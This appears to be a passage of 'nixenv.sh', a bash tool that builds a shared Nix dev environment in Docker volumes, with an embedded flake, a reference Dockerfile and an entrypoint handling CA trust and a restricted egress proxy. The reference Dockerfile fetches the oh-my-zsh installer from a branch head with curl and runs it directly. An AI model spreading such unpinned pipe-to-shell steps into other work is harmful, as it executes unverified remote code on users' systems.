#!/usr/bin/env bash
# =============================================================================
# nixenv.sh — self-contained shared Nix dev environment in a Docker volume
# =============================================================================
# This single script embeds every supporting file (flake.nix, the reference
# Dockerfile, the runtime entrypoint, and the home skeleton). On each run it
# writes them into a context dir ($HOME/.nixenv/context by default) and builds
# everything from there — so the script is fully portable: copy just this file.
#
#   1. Materialise the embedded context into $CONTEXT_DIR.
#   2. Create a STANDALONE Docker volume holding the Nix store (/nix).
#   3. A BUILDER container (nixos/nix) realises every flake dep into the volume
#      and installs them into a shared profile that also lives in the volume.
#   4. A BASIC runtime container (debian:stable-slim) mounts the volume read-only
#      at /nix, creates a non-root `app` user, and starts zsh + starship.
#
# Per-project layout (named volumes; <project>/home is only the one-time seed):
#   volume <prefix>_<name>_app       → /app or <project>/app_mount (code; WORKDIR)
#   volume <prefix>_<name>_home      → /home/app (dotfiles, nvim, shell history)
#   volume <prefix>_<name>_databases → /databases (persistent DB data)
#   volume <prefix>_<name>_deploy    → /deploy, in the 'deploy' container only
#                                      (created by the first 'deploy')
#
# Copyright (C) 2026 Thomas Rabaix and nixenv contributors
# Licensed under the GNU General Public License v3.0 or later — see LICENSE.
# This program comes with ABSOLUTELY NO WARRANTY. It is free software, and you
# are welcome to redistribute it under certain conditions.
# =============================================================================

set -euo pipefail

# Bracket ranges in patterns ([a-z], [!a-zA-Z0-9_-]) follow the locale's
# collation in Bash 3.2: on macOS in en_US.UTF-8, [a-z] also matches
# uppercase (and accented) letters, so every name/path check below would let
# them through. Compare bytes. LC_ALL would override LC_COLLATE, so its value
# moves to LANG (the default for every other category) first. (CORE-04)
if [ -n "${LC_ALL:-}" ]; then export LANG="$LC_ALL"; unset LC_ALL; fi
export LC_COLLATE=C

# Bump on release; the Homebrew formula's `test` asserts this matches its tag.
NIXENV_VERSION="0.7.0"

# ── Global settings file ──────────────────────────────────────────────────────
# ~/.nixenv/config holds KEY=VALUE lines for the settings in NIXENV_CONFIG_KEYS,
# so they need not be exported in every shell (every command must see the same
# proxy settings, or a 'start' rewrites the proxy without them). It is PARSED,
# never sourced: no code runs, unknown keys are ignored with a warning, and a
# variable set in the environment (even to "") still wins over the file.
NIXENV_CONFIG="${NIXENV_CONFIG:-$HOME/.nixenv/config}"
NIXENV_CONFIG_KEYS="PROXY_DOMAIN PROXY_NIP_DOMAIN PROXY_BIND PROXY_HTTP_PORT PROXY_HTTPS_PORT PROXY_AUTOSTART PROXY_MKCERT_INSTALL"
load_config() {
  local line key val q
  [ -f "$NIXENV_CONFIG" ] && [ -r "$NIXENV_CONFIG" ] || return 0
  while IFS= read -r line || [ -n "$line" ]; do
    line="${line#"${line%%[![:space:]]*}"}"          # leading blanks
    case "$line" in ""|\#*) continue ;; esac
    line="${line#export }"
    case "$line" in
      *=*) ;;
      *) echo "nixenv: $NIXENV_CONFIG: not KEY=VALUE, ignored: $line" >&2; continue ;;
    esac
    key="${line%%=*}"; key="${key%"${key##*[![:space:]]}"}"
    val="${line#*=}"; val="${val#"${val%%[![:space:]]*}"}"; val="${val%"${val##*[![:space:]]}"}"
    case " $NIXENV_CONFIG_KEYS " in
      *" $key "*) ;;
      *) echo "nixenv: $NIXENV_CONFIG: unknown setting '$key', ignored" >&2; continue ;;
    esac
    # Optional matching quotes around the value.
    case "$val" in
      \"*\"|\'*\') q="${val%"${val#?}"}"; val="${val#"$q"}"; val="${val%"$q"}" ;;
    esac
    # $key is one of NIXENV_CONFIG_KEYS here, so the eval only tests a known name.
    if eval "[ -n \"\${$key+x}\" ]"; then continue; fi   # the environment wins
    printf -v "$key" '%s' "$val"
  done < "$NIXENV_CONFIG"
}
load_config

# ── Configuration (override via env) ─────────────────────────────────────────
SCRIPT_DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
CONTEXT_DIR="${CONTEXT_DIR:-$HOME/.nixenv/context}"  # embedded files written here
FLAKE_DIR="${FLAKE_DIR:-$CONTEXT_DIR}"               # dir containing flake.nix
HOME_SKEL="${HOME_SKEL:-$CONTEXT_DIR/home-skel}"     # project home template
ENTRYPOINT_FILE="${ENTRYPOINT_FILE:-$CONTEXT_DIR/entrypoint.sh}"
DEPLOY_ENTRYPOINT_FILE="${DEPLOY_ENTRYPOINT_FILE:-$CONTEXT_DIR/deploy-entrypoint.sh}"
BUILDER_IMAGE="${BUILDER_IMAGE:-nixos/nix:2.32.8}"
# Some source builds sandbox with bubblewrap (needs user namespaces the builder
# can't create). Set to 1 to run the nix builder --privileged if you hit that.
# (zmx is installed as a prebuilt binary, so this is off by default.)
BUILDER_PRIVILEGED="${BUILDER_PRIVILEGED:-0}"
RUNTIME_IMAGE="${RUNTIME_IMAGE:-debian:stable-slim}"
FLAKE_REF="${FLAKE_REF:-.#default}"                  # what to build/install from the flake
PROFILE="${PROFILE:-/nix/var/nix/profiles/shared}"  # base profile path INSIDE /nix
PROJECT_ATTR="${PROJECT_ATTR:-default}"              # flake output attr installed from a project repo
SSHD_PORT="${SSHD_PORT:-2222}"                       # unprivileged in-container sshd port (non-root)
CONTAINER_PREFIX="${CONTAINER_PREFIX:-nixenv}"       # container name = <prefix>-<project>
# Every engine-side name follows the prefix — containers, volumes, networks AND
# the store — so two prefixes on one engine share nothing ('stop' with no
# project only sweeps its own). dev/flake.nix's wrappers use 'nixdev', so a
# nested nixenv can never touch the hosted one. With the default prefix these
# are the historical names.
NIX_VOLUME="${NIX_VOLUME:-${CONTAINER_PREFIX}__nixos_store}"  # standalone Docker volume for /nix
APP_USER="${APP_USER:-app}"                          # non-root user in the runtime container
# Projects always live in ~/.nixenv/projects. NIXENV_PROJECTS_DIR exists ONLY for
# the test suite (isolation) — it is intentionally not a documented user setting.
PROJECTS_DIR="${NIXENV_PROJECTS_DIR:-$HOME/.nixenv/projects}"
CLAUDE_DIR="${CLAUDE_DIR:-$HOME/.nixenv/claude}"     # shared Claude CLI creds/config dir (~/.claude)
CLAUDE_JSON="${CLAUDE_JSON:-$HOME/.nixenv/claude.json}" # shared Claude global config file (~/.claude.json)
CONTAINER_ENGINE="${CONTAINER_ENGINE:-}"             # docker|podman; empty = auto-detect
ENGINE_FILE="${ENGINE_FILE:-$HOME/.nixenv/engine}"   # remembered engine choice
GITHUB_TOKEN_FILE="${GITHUB_TOKEN_FILE:-$HOME/.nixenv/github_token}"  # optional, raises GitHub's API limit
GITHUB_TOKEN_SKIP="${GITHUB_TOKEN_SKIP:-$HOME/.nixenv/github_token.skip}" # "don't ask again" marker
IMPORT_DIR="${IMPORT_DIR:-$HOME/.nixenv/import}"     # 'import' unpacks archives here (not /tmp)
SSH_REMOTE_FILE="${SSH_REMOTE_FILE:-$HOME/.nixenv/ssh-remote}"  # 'ssh-config --remote' on: projects accept this host's login keys
HOST_AUTHORIZED_KEYS="${HOST_AUTHORIZED_KEYS:-$HOME/.ssh/authorized_keys}"
ENGINE=""                                            # resolved at runtime

# --- Reverse proxy (nixenv proxy) --------------------------------------------
PROXY_NET="${PROXY_NET:-${CONTAINER_PREFIX}_net}"    # shared user network all projects join
# Shared helpers are '<prefix>__<name>': '<prefix>-<name>' is the PROJECTS'
# namespace (container_name), and '__' can't come out of a project name.
PROXY_NAME="${CONTAINER_PREFIX}__proxy"              # the Caddy proxy container name
PROXY_DIR="${PROXY_DIR:-$HOME/.nixenv/proxy}"        # Caddyfile + certs + caddy data
PROXY_DOMAIN="${PROXY_DOMAIN:-nixenv.localhost}"     # base domain: <project>-<port>.<PROXY_DOMAIN>
PROXY_NIP_DOMAIN="${PROXY_NIP_DOMAIN-127.0.0.1.nip.io}" # also <project>-<port>-<this> (wildcard DNS); empty = off
PROXY_HTTP_PORT="${PROXY_HTTP_PORT:-80}"             # host port → caddy 8080 (use 8080 for podman rootless)
PROXY_HTTPS_PORT="${PROXY_HTTPS_PORT:-443}"          # host port → caddy 8443 (use 8443 for podman rootless)
PROXY_BIND="${PROXY_BIND:-}"                         # extra host IPs for 80/443 (e.g. a Tailscale IP); 127.0.0.1 always
PROXY_AUTOSTART="${PROXY_AUTOSTART:-1}"              # auto-start the proxy on 'run' (0 to disable)
EGRESS_PORT="${EGRESS_PORT:-3128}"                   # squid egress port INSIDE the egress container (not published)
EGRESS_NAME="${CONTAINER_PREFIX}__egress"            # egress container: squid (+ mitmproxy while capturing)
EGRESS_NET="${EGRESS_NET:-${PROXY_NET}-egress}"      # its own outbound network; only it + Caddy join it
EGRESS_LINK="${CONTAINER_PREFIX}__egress-link"       # its alias on EGRESS_NET ('__': no project can own it)
EGRESS_DATA_DIR="${EGRESS_DATA_DIR:-$PROXY_DIR/egress-data}"  # squid log, captures, mitmproxy CA
DASHBOARD_DIR="$PROXY_DIR/www"                       # the dashboard Caddy serves at https://$PROXY_DOMAIN/ ('ps')
CAPTURE_WEB_IN_PORT=8081                             # mitmweb UI port inside the egress container (reached via Caddy: <p>-mitm.<domain>)
CAPTURE_EGRESS_BASE=8100                             # + n: project n's egress listener (loopback, squid's peer)
CAPTURE_INGRESS_BASE=8200                            # + n: project n's ingress listener (Caddy only)

# --- Templates (init --template=<name|url|path>) ------------------------------
# A template is ONE file: the project's flake.nix. Short names resolve against
# this base; full URLs and local paths are used as-is.
# The default is PINNED to what shipped with this script, never `main`:
#   1. templates/ next to the script (a git clone),
#   2. ../share/nixenv/templates (Homebrew's pkgshare, installed with the release),
#   3. else the GitHub tag matching NIXENV_VERSION.
# Set TEMPLATE_BASE=https://raw.githubusercontent.com/rande/nixenv/main/templates
# explicitly to follow main.
if [ -z "${TEMPLATE_BASE:-}" ]; then
  if [ -f "$SCRIPT_DIR/templates/wordpress.nix" ]; then
    TEMPLATE_BASE="file://$SCRIPT_DIR/templates"
  elif [ -d "$SCRIPT_DIR/../share/nixenv/templates" ]; then
    TEMPLATE_BASE="file://$(cd "$SCRIPT_DIR/../share/nixenv/templates" && pwd)"
  else
    TEMPLATE_BASE="https://raw.githubusercontent.com/rande/nixenv/v$NIXENV_VERSION/templates"
  fi
fi
TEMPLATE_CACHE="$HOME/.nixenv/templates"             # fetched templates are cached here

# ── Pretty output ────────────────────────────────────────────────────────────
c_blue='\033[1;34m'; c_green='\033[1;32m'; c_yellow='\033[1;33m'; c_red='\033[1;31m'; c_reset='\033[0m'
# NIXENV_QUIET=1 silences progress (log/ok) — 'start' without -v sets it for
# everything it calls. warn and die always print.
log()  { if [ "${NIXENV_QUIET:-0}" = 1 ]; then return 0; fi; printf "${c_blue}==>${c_reset} %s\n" "$*"; }
ok()   { if [ "${NIXENV_QUIET:-0}" = 1 ]; then return 0; fi; printf "${c_green}✓${c_reset} %s\n" "$*"; }
warn() { printf "${c_yellow}!${c_reset} %s\n" "$*"; }
die()  { printf "${c_red}✗ %s${c_reset}\n" "$*" >&2; exit 1; }

# =============================================================================
# The base flake's lock as of this release (TOOL-09): without it, the first
# `build` on each machine resolved whatever the channels pointed at that day,
# so two users of one version got different toolchains. Refresh it with
#   ./nixenv.sh update && ./dev/embed-flake-lock.sh
# (release.sh warns while it is empty). Empty = no lock shipped.
embedded_flake_lock() {
  cat <<'NIXENV_FLAKE_LOCK'
{
  "nodes": {
    "nixpkgs": {
      "locked": {
        "lastModified": 1797719385,
        "narHash": "sha256-UgwRsfGoNoMjKFOyAY/xWPsF2XcxUUAt54h///W4ceU=",
        "owner": "NixOS",
        "repo": "nixpkgs",
        "rev": "278fc0985ac9e8660f513971a9192699f0b63dd1",
        "type": "github"
      },
      "original": {
        "owner": "NixOS",
        "ref": "nixos-26.11",
        "repo": "nixpkgs",
        "type": "github"
      }
    },
    "nixpkgs-unstable": {
      "locked": {
        "lastModified": 1797460341,
        "narHash": "sha256-NxW4dvb9hbBje56jymYsBWiG0ychvcbDJknuLDnO7zE=",
        "owner": "NixOS",
        "repo": "nixpkgs",
        "rev": "23bf3288d87fd6d46b0f2ef6e7050b770839f5d6",
        "type": "github"
      },
      "original": {
        "owner": "NixOS",
        "ref": "nixos-unstable",
        "repo": "nixpkgs",
        "type": "github"
      }
    },
    "root": {
      "inputs": {
        "nixpkgs": "nixpkgs",
        "nixpkgs-unstable": "nixpkgs-unstable"
      }
    }
  },
  "root": "root",
  "version": 7
}
NIXENV_FLAKE_LOCK
}

# =============================================================================
# materialize_context — write all embedded files into $CONTEXT_DIR
# =============================================================================
# Called at the start of every real command. An existing flake.lock is NOT
# touched, so it persists across runs (`update` rolls it forward); a missing one
# is seeded from the lock this release ships (TOOL-09). Heredocs are
# single-quoted: content is written verbatim.
materialize_context() {
  local c="$CONTEXT_DIR"
  mkdir -p "$c/home-skel/.config/nvim" "$c/home-skel/.ssh"
  if [ ! -e "$c/flake.lock" ] && [ -n "$(embedded_flake_lock)" ]; then
    embedded_flake_lock > "$c/flake.lock"
  fi

  cat > "$c/flake.nix" <<'NIXENV_FLAKE'
{
  description = "Shared NixOS dev environment (store lives in a Docker volume)";

  # Stable channel for the whole toolchain; unstable ONLY for fast-moving tools
  # like the Claude CLI. Run `nixenv.sh update` to roll the locked revs forward.
  inputs.nixpkgs.url = "github:NixOS/nixpkgs/nixos-26.11";
  inputs.nixpkgs-unstable.url = "github:NixOS/nixpkgs/nixos-unstable";

  outputs = { self, nixpkgs, nixpkgs-unstable }:
    let
      systems = [ "x86_64-linux" "aarch64-linux" ];
      forAllSystems = nixpkgs.lib.genAttrs systems;
    in
    {
      # `packages.<system>.default` is a single buildEnv that aggregates every
      # tool into one /bin. The orchestration script installs it into a profile
      # inside the Docker volume, so the runtime container only needs one PATH
      # entry: <profile>/bin.
      packages = forAllSystems (system:
        let
          pkgs = import nixpkgs { inherit system; };
          # The Claude CLI is the only unfree package: allow it by NAME, so
          # nothing else unfree can slip into every project's toolchain.
          unstable = import nixpkgs-unstable {
            inherit system;
            config.allowUnfreePredicate = p:
              builtins.elem (nixpkgs.lib.getName p) [ "claude-code" ];
          };
          # zmx: session persistence (github:neurosnap/zmx). Installed as a
          # PREBUILT static-musl binary — building from source uses zig2nix +
          # bubblewrap, which needs user namespaces the builder container can't
          # create. PINNED by sha256: the build stays pure, and a
          # changed upstream artifact fails the build instead of landing in
          # every container. To upgrade, bump zmxVersion AND both hashes — take
          # them from the release's .sha256 files (zmx.sh/a/<asset>.sha256), which
          # must equal GitHub's asset digests. See RELEASING.md.
          zmxVersion = "0.8.1";
          zmxHashes = {
            x86_64-linux  = "dfd75720b942466f28870731cc86dbc07afa72fb8f3bd5eeb4ff707e4eecebe8";
            aarch64-linux = "943eb44c812333fd450da12097521afd3339436e86f8c2ac618b905c4c9ece68";
          };
          zmxArch = if system == "aarch64-linux" then "aarch64" else "x86_64";
          zmxAsset = "zmx-${zmxVersion}-linux-${zmxArch}.tar.gz";
          zmxSrc = pkgs.fetchurl {
            urls = [
              "https://github.com/neurosnap/zmx/releases/download/v${zmxVersion}/${zmxAsset}"
              "https://zmx.sh/a/${zmxAsset}"
            ];
            sha256 = zmxHashes.${system};
          };
          zmxPkg = pkgs.runCommand "zmx-${zmxVersion}" { } ''
            mkdir src
            tar -xzf ${zmxSrc} -C src
            bin=$(find src -type f -name zmx | head -n1)
            [ -n "$bin" ] || { echo "zmx binary not found in ${zmxAsset}" >&2; exit 1; }
            install -Dm755 "$bin" $out/bin/zmx
          '';
        in
        {
          default = pkgs.buildEnv {
            name = "nixos-dev-env";
            # Pull in man pages, but NOT "doc": some packages (e.g. python3.12)
            # fail to build their doc output, which would break the whole env.
            extraOutputsToInstall = [ "man" ];
            paths = with pkgs; [
              # ── Core dev tools ─────────────────────────────────────────────
              (lib.hiPrio git) # full git wins over propagated git-minimal
              vim
              htop
              btop
              zsh
              oh-my-zsh
              zsh-autosuggestions
              zsh-syntax-highlighting
              tig
              delta
              lazygit
              curl
              wget
              iputils      # ping
              dnsutils     # host, dig, nslookup
              caddy        # ingress reverse proxy for the shared 'nixenv proxy' container
              squid        # egress allowlist proxy (restricted projects), runs in the egress container
              mitmproxy    # 'nixenv capture': records restricted projects' traffic, behind squid.
                           # A Python app, but nixpkgs wraps it — no python on PATH.
              socat        # ssh-over-CONNECT ProxyCommand + tcp relays for restricted projects
              age          # 'nixenv deploy': encrypt secrets to a public key (no runtime needed)
              sops         # 'nixenv deploy': encrypted secrets files (Go binary, no runtime)
              rsync
              jq
              yq-go
              ripgrep
              fd
              fzf
              bat
              zoxide
              tree
              zmxPkg       # zmx — terminal session persistence (github:neurosnap/zmx)
              direnv
              starship
              tldr
              ncdu
              unzip
              gnused
              gnugrep
              gawk
              coreutils
              findutils
              less
              openssh
              runit
              cacert

              # ── Languages & runtimes: NONE, on purpose ────────────────────
              # The base is a shell + editor + CLI toolbox shared by every
              # project. Language runtimes (Node, PHP, Python, Go, Rust, Ruby…),
              # their package managers and their language servers belong in a
              # PER-PROJECT flake (`nixenv build <project>`), so each project
              # pins its own versions and nothing pays for what it doesn't use.
              # See templates/ for complete examples.

              # ── Build tools (compile native deps: node-gyp, wheels, etc.) ──
              gnumake
              gcc
              binutils
              pkg-config
              cmake
              autoconf
              automake
              libtool

              # ── Editor: Neovim (AstroNvim) ────────────────────────────────
              # Only servers that need no language runtime on PATH: lua (for the
              # nvim config itself) and bash. Everything else — pyright, gopls,
              # intelephense, rust-analyzer, ruby-lsp, typescript-language-server
              # — goes in the PROJECT's flake next to the runtime it serves.
              neovim
              tree-sitter          # parser generator AstroNvim uses
              lua-language-server  # for editing the nvim config itself
              bash-language-server # shell scripts (bash is always present)

              # ── AI tooling (from nixpkgs-unstable only) ────────────────────
              unstable.claude-code

              # ── Misc handy tools ───────────────────────────────────────────
              httpie
              entr
              watchexec
              dust
              procs
              procps
              sd
              tokei
              hyperfine
              glow
              difftastic
            ];
          };
        });

      # Optional: `nix develop` works too if you have Nix on the host.
      devShells = forAllSystems (system:
        let pkgs = import nixpkgs { inherit system; };
        in {
          default = pkgs.mkShell {
            packages = [ self.packages.${system}.default ];
          };
        });
    };
}
NIXENV_FLAKE

  cat > "$c/Dockerfile" <<'NIXENV_DOCKERFILE'
# =============================================================================
# NixOS Development Container  (REFERENCE — not used by nixenv.sh)
# =============================================================================
# Kept for reference: the original monolithic image that baked every tool in.
# nixenv.sh instead shares a single Nix store via a Docker volume.
# =============================================================================

FROM nixos/nix:2.32.8

ARG NIXPKGS_CHANNEL=nixos-26.11
ARG NODE_MAJOR=22
ARG PHP_PKG=85
ARG RUST_CHANNEL=stable
ARG PYTHON_PKG=312
ARG OH_MY_ZSH_THEME=robbyrussell

ENV NIX_PATH="nixpkgs=channel:${NIXPKGS_CHANNEL}" \
    LANG=en_US.UTF-8 \
    TERM=xterm-256color \
    SHELL=/root/.nix-profile/bin/zsh \
    EDITOR=vim

RUN set -eux \
    && nix-channel --add "https://nixos.org/channels/${NIXPKGS_CHANNEL}" nixpkgs \
    && nix-channel --update \
    && nix-env -iA \
        nixpkgs.vim nixpkgs.htop nixpkgs.btop nixpkgs.zsh \
        nixpkgs.zsh-autosuggestions nixpkgs.zsh-syntax-highlighting \
        nixpkgs.tig nixpkgs.delta nixpkgs.lazygit nixpkgs.curl nixpkgs.wget \
        nixpkgs.rsync nixpkgs.jq nixpkgs.yq-go nixpkgs.ripgrep nixpkgs.fd \
        nixpkgs.fzf nixpkgs.bat nixpkgs.zoxide nixpkgs.tree \
        nixpkgs.direnv nixpkgs.starship nixpkgs.tldr nixpkgs.ncdu \
        nixpkgs.unzip nixpkgs.gnused nixpkgs.gnugrep nixpkgs.gawk \
        nixpkgs.coreutils nixpkgs.findutils nixpkgs.less nixpkgs.openssh nixpkgs.cacert \
        nixpkgs.nodejs_${NODE_MAJOR} nixpkgs.go_latest nixpkgs.rustup \
        nixpkgs.php${PHP_PKG} nixpkgs.php${PHP_PKG}Packages.composer \
        nixpkgs.python${PYTHON_PKG} nixpkgs.uv nixpkgs.sqlite \
        nixpkgs.httpie nixpkgs.entr nixpkgs.watchexec nixpkgs.dust nixpkgs.procs \
        nixpkgs.procps nixpkgs.sd nixpkgs.tokei nixpkgs.hyperfine nixpkgs.glow \
        nixpkgs.difftastic \
    && printf '%s\n' 'with import <nixpkgs> {}; lib.hiPrio git' > /tmp/git-hiprio.nix \
    && nix-env -if /tmp/git-hiprio.nix \
    && rustup default ${RUST_CHANNEL} \
    && rustup component add rust-src rust-analyzer clippy rustfmt \
    && sh -c "$(curl -fsSL https://raw.githubusercontent.com/ohmyzsh/ohmyzsh/master/tools/install.sh)" "" --unattended \
    && nix-collect-garbage -d \
    && nix-store --optimise \
    && rm -rf /tmp/*

WORKDIR /workspace
VOLUME ["/workspace"]
ENTRYPOINT ["/root/.nix-profile/bin/zsh"]
NIXENV_DOCKERFILE

  cat > "$c/entrypoint.sh" <<'NIXENV_ENTRYPOINT'
#!/bin/sh
# =============================================================================
# Runtime container entrypoint — runs ENTIRELY as a non-root user
# =============================================================================
# The container is started with `--user <uid>:<gid>` (your host id). The login
# user ("app") is resolved from a bind-mounted /etc/passwd; HOME (/home/app) and
# /app are writable bind-mounts/volumes owned by that uid. Nothing here needs
# root: sshd runs unprivileged on a high port (2222) with no privilege
# separation, writing its keys/config/runit-service into the writable HOME.
# =============================================================================
set -eu

APP_USER="${APP_USER:-app}"
PROFILE="${PROFILE:-/nix/var/nix/profiles/shared}"
ZSH_BIN="$PROFILE/bin/zsh"
HOME_DIR="${HOME:-/home/$APP_USER}"
SSHD_PORT="${SSHD_PORT:-2222}"
APP_MOUNT="${NIXENV_APP_MOUNT:-/app}"   # where the code volume is mounted

mkdir -p "$HOME_DIR/.cache/omz" "$HOME_DIR/.ssh" 2>/dev/null || true
chmod 700 "$HOME_DIR/.ssh" 2>/dev/null || true

# --- CA bundle ---------------------------------------------------------------
# The shared store ships a CA bundle. When nixenv mounts the reverse proxy's root
# CA (mkcert's or Caddy's internal), merge the two into a writable bundle so
# https://*.<proxy domain> is TRUSTED inside the container — curl, PHP, Node,
# Python, git all read one of the vars exported below. Falls back to the store
# bundle untouched when no proxy CA is mounted.
# /etc/nixenv-capture-ca.crt is mitmproxy's CA, mounted once 'nixenv capture'
# has been on for this project: it is what lets the egress container read this
# project's HTTPS. 'capture untrust' + restart = no longer trusted.
_NIXENV_CA_BUNDLE="$PROFILE/etc/ssl/certs/ca-bundle.crt"
_NIXENV_NODE_CA=""
_extra_cas=""
for _ca in /etc/nixenv-proxy-ca.crt /etc/nixenv-capture-ca.crt; do
  [ -f "$_ca" ] && _extra_cas="$_extra_cas $_ca"
done
if [ -n "$_extra_cas" ]; then
  # shellcheck disable=SC2086
  if cat "$PROFILE/etc/ssl/certs/ca-bundle.crt" $_extra_cas > "$HOME_DIR/.nixenv-ca-bundle.crt" 2>/dev/null \
     && cat $_extra_cas > "$HOME_DIR/.nixenv-extra-ca.crt" 2>/dev/null; then
    _NIXENV_CA_BUNDLE="$HOME_DIR/.nixenv-ca-bundle.crt"
    # Node ignores SSL_CERT_FILE; it needs NODE_EXTRA_CA_CERTS (the extra certs
    # only, not the bundle) — ONE file, hence the second concatenation.
    _NIXENV_NODE_CA="export NODE_EXTRA_CA_CERTS=\"$HOME_DIR/.nixenv-extra-ca.crt\""
  fi
fi
export SSL_CERT_FILE="$_NIXENV_CA_BUNDLE" NIX_SSL_CERT_FILE="$_NIXENV_CA_BUNDLE"
export CURL_CA_BUNDLE="$_NIXENV_CA_BUNDLE" REQUESTS_CA_BUNDLE="$_NIXENV_CA_BUNDLE"
export GIT_SSL_CAINFO="$_NIXENV_CA_BUNDLE"
[ -n "$_NIXENV_NODE_CA" ] && export NODE_EXTRA_CA_CERTS="$HOME_DIR/.nixenv-extra-ca.crt"

# --- Shared profile + shell config available to every zsh --------------------
# .zshenv is sourced for login and non-login shells alike. $PROFILE etc. are
# baked in at write time; \$HOME / \$NIXENV_* stay literal for zsh to evaluate.
cat > "$HOME_DIR/.zshenv" <<EOF
export PROFILE="$PROFILE"
export NIXENV_PROJECT="${NIXENV_PROJECT:-}"
export NIXENV_APP_MOUNT="$APP_MOUNT"
# Claude CLI: name this project's transcript dir after the project instead of
# an encoded cwd. Matches the ~/.claude/projects mount cmd_run sets up, and is
# repeated here because sshd builds a FRESH environment for login shells —
# the container's -e never reaches an ssh/zmx session.
export CLAUDE_CODE_PROJECT_DIR_NAME="nixenv-${NIXENV_PROJECT:-unknown}"
export NIXENV_EXTRA_PROFILE="${NIXENV_EXTRA_PROFILE:-}"
# zmx finds its sessions in ZMX_DIR, else \$XDG_RUNTIME_DIR/zmx, else /tmp.
# Pin it: a project setup that exported XDG_RUNTIME_DIR (for rootless podman)
# made 'zmx list' in a shell miss every session started over ssh.
export ZMX_DIR="/tmp/zmx-$(id -u)"
# PATH order: the user's own ~/.local/bin wins over everything (pip --user,
# pipx, hand-dropped binaries — it lives in the home volume, so it persists),
# then the per-project profile (extra tooling), then base.
_nixenv_extra=""
[ -n "\$NIXENV_EXTRA_PROFILE" ] && [ -d "\$NIXENV_EXTRA_PROFILE/bin" ] && _nixenv_extra="\$NIXENV_EXTRA_PROFILE/bin:"
export PATH="\$HOME/.local/bin:\${_nixenv_extra}$PROFILE/bin:\$HOME/.cargo/bin:/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin"
export ZSH="$PROFILE/share/oh-my-zsh"
export ZSH_CACHE_DIR="\$HOME/.cache/omz"
export SSL_CERT_FILE="$_NIXENV_CA_BUNDLE"
export NIX_SSL_CERT_FILE="$_NIXENV_CA_BUNDLE"
export CURL_CA_BUNDLE="$_NIXENV_CA_BUNDLE"
export REQUESTS_CA_BUNDLE="$_NIXENV_CA_BUNDLE"
export GIT_SSL_CAINFO="$_NIXENV_CA_BUNDLE"
$_NIXENV_NODE_CA
export EDITOR=vim
export LANG=C.UTF-8
EOF

# --- Egress restriction (set only for restricted projects) ------------------
# NIXENV_EGRESS_PROXY=http://<proxy-container>:<port>. The container has no
# route to the internet (internal network); this proxy is the only way out.
# 1. Export the proxy env vars every HTTP-family tool honours.
# 2. Route ssh through the proxy's CONNECT tunnel (socat), so git-over-ssh and
#    plain ssh to VALIDATED hosts work; everything else is denied by the proxy.
if [ -n "${NIXENV_EGRESS_PROXY:-}" ]; then
  # Internal traffic must NOT go through the proxy: sibling containers on the
  # shared/internal networks, this project itself, and any name in /etc/hosts.
  # (Squid denies RFC1918 by design, so proxying these would break them.)
  # Private ranges cover container networks; hostnames cover DNS-by-name.
  _noproxy="localhost,127.0.0.1,::1,10.0.0.0/8,172.16.0.0/12,192.168.0.0/16,.localhost,.local,.internal"
  # Every declared /etc/hosts.extra name is internal by definition.
  for _hf in "${NIXENV_EXTRA_PROFILE:-}/etc/hosts.extra" /etc/hosts.extra; do
    [ -f "$_hf" ] || continue
    while read -r _ip _nm _rest; do
      case "$_ip" in \#*|"") continue;; esac
      [ -n "$_nm" ] && _noproxy="$_noproxy,$_nm"
    done < "$_hf"
  done
  # The project's own container name/hostname.
  # (container names are <prefix>-<name>; the prefix is passed in by 'run')
  _cpfx="${NIXENV_CONTAINER_PREFIX:-nixenv}"
  [ -n "${NIXENV_PROJECT:-}" ] && _noproxy="$_noproxy,$NIXENV_PROJECT,$_cpfx-$NIXENV_PROJECT"

  # Export in THIS process too, so runit project services (php-fpm, workers, …)
  # inherit the proxy env — they never source .zshenv.
  export HTTP_PROXY="$NIXENV_EGRESS_PROXY"  HTTPS_PROXY="$NIXENV_EGRESS_PROXY"
  export http_proxy="$NIXENV_EGRESS_PROXY"  https_proxy="$NIXENV_EGRESS_PROXY"
  export NO_PROXY="$_noproxy" no_proxy="$_noproxy"
  cat >> "$HOME_DIR/.zshenv" <<EOF
export HTTP_PROXY="$NIXENV_EGRESS_PROXY"
export HTTPS_PROXY="$NIXENV_EGRESS_PROXY"
export http_proxy="$NIXENV_EGRESS_PROXY"
export https_proxy="$NIXENV_EGRESS_PROXY"
export NO_PROXY="$_noproxy"
export no_proxy="$_noproxy"
EOF
  _ep="${NIXENV_EGRESS_PROXY#http://}"; _ep="${_ep%/}"
  _ephost="${_ep%%:*}"; _epport="${_ep##*:}"
  # The blocks below are written ONCE (marker-guarded) into the home volume, so
  # they keep the egress address they were written with. When it changes
  # (squid moved from <prefix>-proxy to <prefix>-egress, then to
  # <prefix>__egress), rewrite the old
  # address in place — otherwise yarn/npm/ssh would keep using a proxy that no
  # longer exists. The previous address: our record, else the old .npmrc block.
  _prev="$(cat "$HOME_DIR/.nixenv-egress-proxy" 2>/dev/null || true)"
  [ -n "$_prev" ] || _prev="$(sed -n '/^# nixenv-egress/,/^noproxy=/s/^https-proxy=//p' "$HOME_DIR/.npmrc" 2>/dev/null | head -n 1)"
  if [ -n "$_prev" ] && [ "$_prev" != "$NIXENV_EGRESS_PROXY" ]; then
    _pp="${_prev#http://}"; _pp="${_pp%/}"; _phost="${_pp%%:*}"; _pport="${_pp##*:}"
    for _f in "$HOME_DIR/.npmrc" "$HOME_DIR/.yarnrc" "$HOME_DIR/.ssh/config"; do
      [ -f "$_f" ] || continue
      # cat > (not mv): keep the file's inode, mode and owner.
      sed -e "s#$_prev#$NIXENV_EGRESS_PROXY#g" \
          -e "s#PROXY:$_phost:%h:%p,proxyport=$_pport#PROXY:$_ephost:%h:%p,proxyport=$_epport#" \
          -e "/^Host \\* /s# !$_phost # !$_ephost #" \
          "$_f" > "$_f.nixenv-tmp" && cat "$_f.nixenv-tmp" > "$_f"
      rm -f "$_f.nixenv-tmp"
    done
    echo "nixenv: egress proxy moved: $_prev → $NIXENV_EGRESS_PROXY (updated .npmrc/.yarnrc/.ssh/config)"
  fi
  printf '%s\n' "$NIXENV_EGRESS_PROXY" > "$HOME_DIR/.nixenv-egress-proxy"
  mkdir -p "$HOME_DIR/.ssh"; touch "$HOME_DIR/.ssh/config"
  if ! grep -q '^# nixenv-egress' "$HOME_DIR/.ssh/config" 2>/dev/null; then
